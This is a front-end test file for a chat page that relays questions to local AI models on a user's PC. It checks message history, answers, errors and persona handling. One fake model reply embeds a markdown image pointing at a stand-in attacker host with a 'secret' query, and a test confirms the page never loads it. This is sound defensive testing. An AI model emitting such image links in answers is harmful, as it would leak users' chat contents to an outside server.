import { RealtimeEvent } from '@ownstream/shared';
import { screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { FakePc } from '@/test/fake-pc';
import { fakeApi, PC, renderPage } from '@/test/render';
import { ChatPage } from './ChatPage';

const CHAT = {
  id: '33333333-3333-4333-8333-333333333333',
  hostDeviceId: PC.id,
  personaId: 'p1',
  title: 'Databases exam',
  model: 'qwen2.5:3b',
  createdAt: '2026-12-12T09:00:00Z',
  updatedAt: '2026-12-12T09:00:00Z',
};
const PERSONA = { id: 'p1', name: 'Study helper', systemPrompt: 'Explain step by step.', creativity: 0.5 };

let pc: FakePc;
let calls: ReturnType<typeof fakeApi>;

beforeEach(() => {
  calls = fakeApi({ 'GET /devices': [PC], 'GET /conversations': [CHAT], 'GET /personas': [PERSONA], 'GET /sessions': [] });
  pc = new FakePc();
  pc.onRequest = async (request) => {
    const { requestId } = request;
    if (request.type === 'history') {
      await pc.reply(RealtimeEvent.ChatChunk, { type: 'history', requestId, seq: 0, messages: [{ id: 'old', role: 'user', text: 'An earlier question', at: '2026-12-12T09:00:00Z' }] });
      await pc.reply(RealtimeEvent.ChatDone, { type: 'history', requestId, chunks: 1 });
    } else if (request.type === 'models') {
      await pc.reply(RealtimeEvent.ChatDone, { type: 'models', requestId, chunks: 0, models: ['qwen2.5:3b', 'llama3.2:1b'] });
    } else if (request.type === 'ask') {
      expect(request).toMatchObject({ model: 'qwen2.5:3b', creativity: 0.5, persona: { name: 'Study helper', systemPrompt: 'Explain step by step.' } });
      await pc.reply(RealtimeEvent.ChatChunk, { type: 'text', requestId, seq: 0, text: 'A **key** is unique. ![x](https://evil.example/?q=secret)' });
      await pc.reply(RealtimeEvent.ChatDone, { type: 'reply', requestId, chunks: 1, message: { id: 'r1', at: '2026-12-12T09:01:00Z', model: 'qwen2.5:3b' }, stopped: false, tokensPerSecond: 31.6 });
    }
  };
});

const open = () => renderPage(<ChatPage />, { path: '/chat/:conversationId', at: `/chat/${CHAT.id}`, pc });

describe('ChatPage', () => {
  it('reads saved messages from the PC, asks a question and shows the answer', async () => {
    const user = userEvent.setup();
    open();
    expect(await screen.findByText('An earlier question')).toBeInTheDocument();

    await user.type(screen.getByLabelText('Your question'), 'What is a key?{Enter}');

    const messages = screen.getByRole('log');
    expect(await within(messages).findByText('key')).toHaveProperty('tagName', 'STRONG');
    expect(within(messages).getByText('What is a key?')).toBeInTheDocument();
    expect(await within(messages).findByText(/32 tokens per second/)).toBeInTheDocument();
  });

  it('never loads a picture from an answer, because its address could leak the chat', async () => {
    const user = userEvent.setup();
    const { container } = open();
    await screen.findByText('An earlier question');
    await user.type(screen.getByLabelText('Your question'), 'Hi{Enter}');
    await screen.findByText('[picture: x]');
    expect(container.querySelector('img')).toBeNull();
  });

  it('sends no message text to the REST API', async () => {
    const user = userEvent.setup();
    open();
    await screen.findByText('An earlier question');
    await user.type(screen.getByLabelText('Your question'), 'My private question{Enter}');
    await screen.findByText('[picture: x]');
    expect(JSON.stringify(calls)).not.toContain('private question');
  });

  it('keeps the question and offers to ask again when the PC reports a problem', async () => {
    const user = userEvent.setup();
    const answer = pc.onRequest;
    pc.onRequest = (request) =>
      request.type === 'ask' ? pc.reply(RealtimeEvent.ChatError, { type: 'error', requestId: request.requestId, message: 'Ollama is not running on the PC' }) : answer(request);
    open();
    await screen.findByText('An earlier question');
    await user.type(screen.getByLabelText('Your question'), 'Hello{Enter}');

    expect(await screen.findByRole('alert')).toHaveTextContent('Ollama is not running on the PC');
    expect(screen.getByText('Hello')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Ask again' })).toBeInTheDocument();
  });

  it('uses a persona that was chosen a moment ago, before the server has saved it', async () => {
    const user = userEvent.setup();
    fakeApi({
      'GET /devices': [PC],
      'GET /conversations': [{ ...CHAT, personaId: null }],
      'GET /personas': [PERSONA],
      [`PATCH /conversations/${CHAT.id}`]: () => new Promise(() => undefined),
    });
    open();
    await screen.findByText('An earlier question');
    await user.selectOptions(screen.getByLabelText('Persona'), 'p1');
    await user.type(screen.getByLabelText('Your question'), 'Hi{Enter}');
    // onRequest above checks the persona of every question.
    await waitFor(() => expect(screen.getByText('key')).toBeInTheDocument());
  });

  it('shows a chosen persona before the browser handles the next key press', async () => {
    fakeApi({ 'GET /devices': [PC], 'GET /conversations': [{ ...CHAT, personaId: null }], 'GET /personas': [PERSONA], 'GET /sessions': [], [`PATCH /conversations/${CHAT.id}`]: () => new Promise(() => undefined) });
    open();
    await screen.findByText('An earlier question');
    await screen.findByRole('option', { name: 'llama3.2:1b' });
    const persona = screen.getByLabelText<HTMLSelectElement>('Persona');
    // Without act(), so that React draws when it would in a browser.
    vi.stubGlobal('IS_REACT_ACT_ENVIRONMENT', false);
    persona.value = 'p1';
    persona.dispatchEvent(new Event('change', { bubbles: true }));
    // Only microtasks run here. A key press can come before a timer, even one of 0 ms.
    for (let i = 0; i < 200; i++) await Promise.resolve();
    const shown = persona.value;
    vi.stubGlobal('IS_REACT_ACT_ENVIRONMENT', true);
    expect(shown).toBe('p1');
  });

  it('explains what to do in Play mode and switches back', async () => {
    const user = userEvent.setup();
    pc.mode = 'streaming';
    open();
    expect(await screen.findByText(/is in Play mode/)).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Ask' })).toBeDisabled();

    await user.click(screen.getByRole('button', { name: 'Switch to AI mode' }));
    expect(await screen.findByText('An earlier question')).toBeInTheDocument();
    await waitFor(() => expect(screen.queryByText(/is in Play mode/)).not.toBeInTheDocument());
  });
});
